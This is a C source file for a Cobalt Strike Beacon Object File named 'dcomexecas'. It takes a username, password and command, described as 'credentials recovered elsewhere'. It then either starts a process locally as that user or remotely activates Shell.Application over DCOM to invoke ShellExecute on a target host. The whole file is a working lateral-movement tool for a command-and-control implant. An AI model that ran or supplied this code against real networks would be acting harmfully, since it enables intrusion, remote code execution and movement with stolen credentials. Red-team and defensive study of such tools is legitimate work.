/*
 * bof-dcomexecas <username> <password> <command> [arguments] [target] [domain]
 *
 * Run a command with credentials recovered elsewhere:
 *
 *   - no target (or "."): start <command> <arguments> locally in that user's
 *     security context.
 *
 *   - target given: activate Shell.Application on the remote host as the
 *     supplied account and invoke ShellExecute.  This is the DCOM
 *     ShellWindows/ShellBrowserWindow execution family.
 *
 * The domain can be given explicitly or embedded in the username as
 * `DOMAIN\user` / `user@domain`.  The password is never printed.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "credhelpers.h"

static const GUID bof_clsid_shell =
    {0x13709620, 0xc279, 0x11ce, {0xa4, 0x9e, 0x44, 0x45, 0x53, 0x54, 0x00, 0x00}};
static const GUID bof_iid_idispatch =
    {0x00020400, 0x0000, 0x0000, {0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46}};
static const GUID bof_iid_null =
    {0x00000000, 0x0000, 0x0000, {0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00}};

static int is_local_target(const char *t)
{
    return !t || !t[0] || bof_stricmp(t, ".") == 0 ||
           bof_stricmp(t, "localhost") == 0;
}

void go(char *args, int alen)
{
    datap parser;
    char *userarg = "", *passarg = "", *command = "", *extra = "";
    char *target = "", *domainarg = "";
    int ulen = 0, plen = 0, clen = 0, elen = 0, tlen = 0, dlen = 0;
    char user[256], domain[256], pass[256], cmdline[2048];
    wchar_t wuser[256], wdomain[256], wpass[256], whost[256];
    wchar_t wfile[1024], wargs[1024];
    COAUTHIDENTITY authid;
    COAUTHINFO ai;
    COSERVERINFO si;
    MULTI_QI qi;
    IDispatch *disp = NULL;
    OLECHAR *name = L"ShellExecute";
    DISPID dispid = 0;
    VARIANT argv[4];
    DISPPARAMS dp;
    EXCEPINFO ei;
    UINT argerr = 0;
    HRESULT hr;
    DWORD pid = 0;
    int coinit = 0, i;

    BeaconDataParse(&parser, args, alen);
    userarg   = BeaconDataExtract(&parser, &ulen);
    passarg   = BeaconDataExtract(&parser, &plen);
    command   = BeaconDataExtract(&parser, &clen);
    extra     = BeaconDataExtract(&parser, &elen);
    target    = BeaconDataExtract(&parser, &tlen);
    domainarg = BeaconDataExtract(&parser, &dlen);

    if (!userarg || !userarg[0] || !passarg || !passarg[0] ||
        !command || !command[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: dcomexecas <username> <password> <command> "
                     "[arguments] [target] [domain]\n");
        return;
    }
    if (!extra) extra = "";
    if (!target) target = "";
    if (!domainarg) domainarg = "";

    bof_cred_split_user(userarg, user, sizeof(user), domain, sizeof(domain));
    if (domainarg[0])
        bof_strncpy(domain, domainarg, sizeof(domain));
    bof_strncpy(pass, passarg, sizeof(pass));

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ dcomexecas ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] account: %s%s%s\n",
                 domain[0] ? domain : "", domain[0] ? "\\" : "", user);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target : %s\n",
                 is_local_target(target) ? "local process" : target);

    if (is_local_target(target)) {
        bof_strncpy(cmdline, command, sizeof(cmdline));
        if (extra[0]) {
            bof_strncat(cmdline, " ", sizeof(cmdline) - bof_strlen(cmdline) - 1);
            bof_strncat(cmdline, extra, sizeof(cmdline) - bof_strlen(cmdline) - 1);
        }
        if (bof_cred_run_local(user, pass, domain, cmdline, &pid) == 0) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] started PID %lu as %s%s%s\n",
                         (unsigned long)pid, domain[0] ? domain : "",
                         domain[0] ? "\\" : "", user);
            BeaconPrintf(CALLBACK_OUTPUT, "[*] command: %s\n", cmdline);
        }
        bof_memzero(pass, sizeof(pass));
        return;
    }

    if (bof_a2w(command, wfile, 1024) <= 0 ||
        bof_a2w(extra, wargs, 1024) < 0 ||
        bof_a2w(user, wuser, 256) <= 0 ||
        bof_a2w(pass, wpass, 256) < 0 ||
        bof_a2w(target, whost, 256) <= 0) {
        bof_error_text("arguments", "a user, password, target or command is too long");
        bof_memzero(pass, sizeof(pass));
        return;
    }
    if (domain[0]) {
        if (bof_a2w(domain, wdomain, 256) <= 0) {
            bof_error_text("domain", "domain name is too long");
            bof_memzero(pass, sizeof(pass));
            return;
        }
    } else {
        wdomain[0] = 0;
    }

    for (i = 0; i < 4; i++)
        OLEAUT32$VariantInit(&argv[i]);

    hr = OLE32$CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (SUCCEEDED(hr)) coinit = 1;
    else if (hr != (HRESULT)0x80010106L) {
        bof_error_hresult("CoInitializeEx", hr, "COM could not be initialized");
        bof_memzero(pass, sizeof(pass));
        return;
    }

    bof_cred_auth_identity(&authid, wuser, wdomain, wpass);

    bof_memzero(&si, sizeof(si));
    bof_memzero(&ai, sizeof(ai));
    ai.dwAuthnSvc = RPC_C_AUTHN_WINNT;
    ai.dwAuthzSvc = RPC_C_AUTHZ_NONE;
    ai.dwAuthnLevel = RPC_C_AUTHN_LEVEL_PKT_PRIVACY;
    ai.dwImpersonationLevel = RPC_C_IMP_LEVEL_IMPERSONATE;
    ai.pAuthIdentityData = &authid;

    si.pwszName = whost;
    si.pAuthInfo = &ai;

    qi.pIID = &bof_iid_idispatch;
    qi.pItf = NULL;
    qi.hr = 0;

    hr = OLE32$CoCreateInstanceEx(&bof_clsid_shell, NULL, CLSCTX_REMOTE_SERVER,
                                  &si, 1, &qi);
    if (FAILED(hr) || !qi.pItf) {
        bof_error_hresult("CoCreateInstanceEx(Shell.Application)",
                          FAILED(hr) ? hr : qi.hr,
                          "DCOM denied activation for the supplied account");
        bof_error_context("target", target);
        goto cleanup;
    }
    disp = (IDispatch *)qi.pItf;

    OLE32$CoSetProxyBlanket((IUnknown *)disp, RPC_C_AUTHN_WINNT,
                            RPC_C_AUTHZ_NONE, NULL,
                            RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                            RPC_C_IMP_LEVEL_IMPERSONATE, &authid, 0);

    hr = disp->lpVtbl->GetIDsOfNames(disp, &bof_iid_null, &name, 1,
                                     LOCALE_USER_DEFAULT, &dispid);
    if (FAILED(hr)) {
        bof_error_hresult("GetIDsOfNames(ShellExecute)", hr,
                          "cannot resolve the ShellExecute method");
        goto cleanup;
    }

    for (i = 0; i < 4; i++)
        argv[i].vt = VT_BSTR;
    /* DISPPARAMS are reversed: rgvarg[0] is the last argument. */
    argv[0].bstrVal = OLEAUT32$SysAllocString(L"open");   /* Operation */
    argv[1].bstrVal = OLEAUT32$SysAllocString(L"");       /* Directory */
    argv[2].bstrVal = OLEAUT32$SysAllocString(wargs);     /* Parameters */
    argv[3].bstrVal = OLEAUT32$SysAllocString(wfile);     /* File */

    if (!argv[0].bstrVal || !argv[1].bstrVal ||
        !argv[2].bstrVal || !argv[3].bstrVal) {
        bof_error_text("SysAllocString", "cannot allocate ShellExecute arguments");
        goto cleanup;
    }

    bof_memzero(&dp, sizeof(dp));
    dp.rgvarg = argv;
    dp.cArgs = 4;
    bof_memzero(&ei, sizeof(ei));

    hr = disp->lpVtbl->Invoke(disp, dispid, &bof_iid_null, LOCALE_USER_DEFAULT,
                              DISPATCH_METHOD, &dp, NULL, &ei, &argerr);
    if (SUCCEEDED(hr))
        BeaconPrintf(CALLBACK_OUTPUT, "[+] ShellExecute fired on %s: %ls %ls\n",
                     target, wfile, wargs);
    else
        bof_error_hresult("Invoke(ShellExecute)", hr,
                          "the remote ShellExecute call failed "
                          "(access denied usually means DCOM hardening)");

cleanup:
    OLEAUT32$VariantClear(&argv[0]);
    OLEAUT32$VariantClear(&argv[1]);
    OLEAUT32$VariantClear(&argv[2]);
    OLEAUT32$VariantClear(&argv[3]);
    if (disp) disp->lpVtbl->Release(disp);
    if (coinit) OLE32$CoUninitialize();
    bof_memzero(wpass, sizeof(wpass));
    bof_memzero(pass, sizeof(pass));
}
